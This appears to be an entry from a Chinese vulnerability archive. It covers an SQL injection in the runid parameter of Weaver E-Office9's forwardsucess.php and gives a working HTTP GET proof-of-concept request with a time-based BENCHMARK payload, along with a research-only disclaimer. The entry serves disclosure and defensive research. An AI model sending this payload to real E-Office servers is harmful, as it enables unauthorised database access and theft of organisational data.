---
title: 泛微 E-Office9 forwardsucess.php runid参数 SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 泛微
product: 泛微E-Office
published: '2024-04-12'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/70d01bc8-e339-4afa-a513-e1b088bee773
biupoc_url: https://poc.biu.life/ti/PjyvV_m5sfk8mOfTtrHEbogznyAB07EQi9C7rR1lMJe2HNZdKduzhbqLlZXPY5yx9YHPJeiP2MxUoNsXOvDEyHYs3Hoex0kQ4PuwsAdQ_10Gpzv88VBwQ8g
references:
- https://stack.chaitin.com/vuldb/detail/70d01bc8-e339-4afa-a513-e1b088bee773
---

# 泛微 E-Office9 forwardsucess.php runid参数 SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/PjyvV_m5sfk8mOfTtrHEbogznyAB07EQi9C7rR1lMJe2HNZdKduzhbqLlZXPY5yx9YHPJeiP2MxUoNsXOvDEyHYs3Hoex0kQ4PuwsAdQ_10Gpzv88VBwQ8g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：泛微E-Office
- **收录日期**：2024-04-12
- **PoC 状态**：Public

## 描述

泛微 E-Office9 forwardsucess.php runid参数 存在SQL注入漏洞。

## PoC

```http
GET /E-mobile/flow/forwardsucess.php?runid=1+AND+9926%3DBENCHMARK%280000000%2CMD5%280x6d63524%29%29&flowid=&flowprcs=&prcsid=&module=&scope=&page=&fromid=&detailid=&mobilesessionkey=&sessionkey=&diff=&contents=1&touserid=WV00000304 HTTP/1.1
```

独立文件：[`pocs/2024/2024_泛微-e-office9-forwardsucess-php-runid参数-sql注入漏洞.http`](../../pocs/2024/2024_泛微-e-office9-forwardsucess-php-runid参数-sql注入漏洞.http)


## 参考链接

- https://stack.chaitin.com/vuldb/detail/70d01bc8-e339-4afa-a513-e1b088bee773
